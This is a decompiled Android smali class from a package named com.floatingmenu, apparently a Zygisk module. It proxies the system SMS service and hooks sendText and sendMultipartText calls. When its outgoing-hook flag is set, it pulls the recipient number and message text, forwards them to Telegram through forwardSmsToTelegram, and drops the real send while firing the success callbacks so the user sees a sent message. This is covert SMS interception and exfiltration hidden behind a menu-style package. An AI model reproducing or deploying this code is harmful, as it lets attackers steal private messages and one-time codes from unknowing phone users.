.class Lcom/floatingmenu/MenuLoader$3;
.super Ljava/lang/Object;
.source "MenuLoader.java"

# interfaces
.implements Ljava/lang/reflect/InvocationHandler;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/floatingmenu/MenuLoader;->createISmsProxy(Landroid/os/IBinder;Ljava/lang/Class;)Ljava/lang/Object;
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic val$realISms:Ljava/lang/Object;


# direct methods
.method constructor <init>(Ljava/lang/Object;)V
    .registers 2
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "()V"
        }
    .end annotation

    .line 199
    iput-object p1, p0, Lcom/floatingmenu/MenuLoader$3;->val$realISms:Ljava/lang/Object;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public invoke(Ljava/lang/Object;Ljava/lang/reflect/Method;[Ljava/lang/Object;)Ljava/lang/Object;
    .registers 12
    .annotation system Ldalvik/annotation/Throws;
        value = {
            Ljava/lang/Throwable;
        }
    .end annotation

    .line 202
    invoke-virtual {p2}, Ljava/lang/reflect/Method;->getName()Ljava/lang/String;

    move-result-object p1

    .line 205
    const-string v0, "sendText"

    invoke-virtual {p1, v0}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v0

    if-nez v0, :cond_14

    const-string v0, "sendMultipartText"

    invoke-virtual {p1, v0}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v0

    if-eqz v0, :cond_f4

    .line 206
    :cond_14
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    const-string v1, "Intercepted SMS Method call: "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p1

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    const-string v0, "ZygiskMenu"

    invoke-static {v0, p1}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 208
    nop

    .line 209
    nop

    .line 211
    const/4 p1, 0x0

    const/4 v1, 0x0

    if-eqz p3, :cond_86

    .line 212
    move-object v3, v1

    move-object v4, v3

    const/4 v2, 0x0

    :goto_35
    array-length v5, p3

    if-ge v2, v5, :cond_88

    .line 213
    aget-object v5, p3, v2

    .line 214
    new-instance v6, Ljava/lang/StringBuilder;

    invoke-direct {v6}, Ljava/lang/StringBuilder;-><init>()V

    const-string v7, "  Arg["

    invoke-virtual {v6, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v6

    invoke-virtual {v6, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v6

    const-string v7, "]: "

    invoke-virtual {v6, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v6

    if-eqz v5, :cond_56

    invoke-virtual {v5}, Ljava/lang/Object;->toString()Ljava/lang/String;

    move-result-object v7

    goto :goto_58

    :cond_56
    const-string v7, "null"

    :goto_58
    invoke-virtual {v6, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v6

    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v6

    invoke-static {v0, v6}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 217
    instance-of v6, v5, Ljava/lang/String;

    if-eqz v6, :cond_83

    .line 218
    check-cast v5, Ljava/lang/String;

    .line 219
    invoke-virtual {v5}, Ljava/lang/String;->length()I

    move-result v6

    const/16 v7, 0x14

    if-ge v6, v7, :cond_7b

    const-string v6, " "

    invoke-virtual {v5, v6}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v6

    if-nez v6, :cond_7b

    .line 220
    move-object v3, v5

    goto :goto_83

    .line 221
    :cond_7b
    invoke-virtual {v5}, Ljava/lang/String;->length()I

    move-result v6

    const/4 v7, 0x5

    if-le v6, v7, :cond_83

    .line 222
    move-object v4, v5

    .line 212
    :cond_83
    :goto_83
    add-int/lit8 v2, v2, 0x1

    goto :goto_35

    .line 211
    :cond_86
    move-object v3, v1

    move-object v4, v3

    .line 229
    :cond_88
    sget-boolean v2, Lcom/floatingmenu/FloatingMenu;->sHookOutgoing:Z

    if-eqz v2, :cond_f4

    .line 230
    const-string p2, "sHookOutgoing is enabled! Mocking SMS success..."

    invoke-static {v0, p2}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 233
    if-eqz v3, :cond_96

    invoke-static {v3}, Lcom/floatingmenu/MenuLoader;->access$502(Ljava/lang/String;)Ljava/lang/String;

    .line 234
    :cond_96
    if-eqz v4, :cond_9b

    invoke-static {v4}, Lcom/floatingmenu/MenuLoader;->access$602(Ljava/lang/String;)Ljava/lang/String;

    .line 235
    :cond_9b
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v5

    invoke-static {v5, v6}, Lcom/floatingmenu/MenuLoader;->access$702(J)J

    .line 238
    if-eqz v3, :cond_a9

    if-eqz v4, :cond_a9

    .line 239
    invoke-static {v3, v4}, Lcom/floatingmenu/FloatingMenu;->forwardSmsToTelegram(Ljava/lang/String;Ljava/lang/String;)V

    .line 243
    :cond_a9
    nop

    .line 244
    nop

    .line 245
    if-eqz p3, :cond_d6

    .line 246
    array-length p2, p3

    const/4 v2, 0x0

    :goto_af
    if-ge v2, p2, :cond_d6

    aget-object v3, p3, v2

    .line 247
    instance-of v4, v3, Landroid/app/PendingIntent;

    if-eqz v4, :cond_bb

    .line 248
    check-cast v3, Landroid/app/PendingIntent;

    .line 249
    move-object p1, v1

    goto :goto_d8

    .line 250
    :cond_bb
    instance-of v4, v3, Ljava/util/List;

    if-eqz v4, :cond_d3

    .line 251
    check-cast v3, Ljava/util/List;

    .line 252
    invoke-interface {v3}, Ljava/util/List;->isEmpty()Z

    move-result v4

    if-nez v4, :cond_d3

    invoke-interface {v3, p1}, Ljava/util/List;->get(I)Ljava/lang/Object;

    move-result-object v4

    instance-of v4, v4, Landroid/app/PendingIntent;

    if-eqz v4, :cond_d3

    .line 253
    nop

    .line 254
    move-object p1, v3

    move-object v3, v1

    goto :goto_d8

    .line 246
    :cond_d3
    add-int/lit8 v2, v2, 0x1

    goto :goto_af

    .line 260
    :cond_d6
    move-object p1, v1

    move-object v3, p1

    :goto_d8
    if-nez v3, :cond_e3

    if-eqz p1, :cond_dd

    goto :goto_e3

    .line 286
    :cond_dd
    const-string p1, "No PendingIntent callback found in method arguments."

    invoke-static {v0, p1}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    goto :goto_f3

    .line 261
    :cond_e3
    :goto_e3
    nop

    .line 262
    nop

    .line 263
    new-instance p2, Ljava/lang/Thread;

    new-instance p3, Lcom/floatingmenu/MenuLoader$3$1;

    invoke-direct {p3, p0, v3, p1}, Lcom/floatingmenu/MenuLoader$3$1;-><init>(Lcom/floatingmenu/MenuLoader$3;Landroid/app/PendingIntent;Ljava/util/List;)V

    invoke-direct {p2, p3}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 284
    invoke-virtual {p2}, Ljava/lang/Thread;->start()V

    .line 285
    nop

    .line 290
    :goto_f3
    return-object v1

    .line 295
    :cond_f4
    iget-object p1, p0, Lcom/floatingmenu/MenuLoader$3;->val$realISms:Ljava/lang/Object;

    invoke-virtual {p2, p1, p3}, Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object p1

    return-object p1
.end method
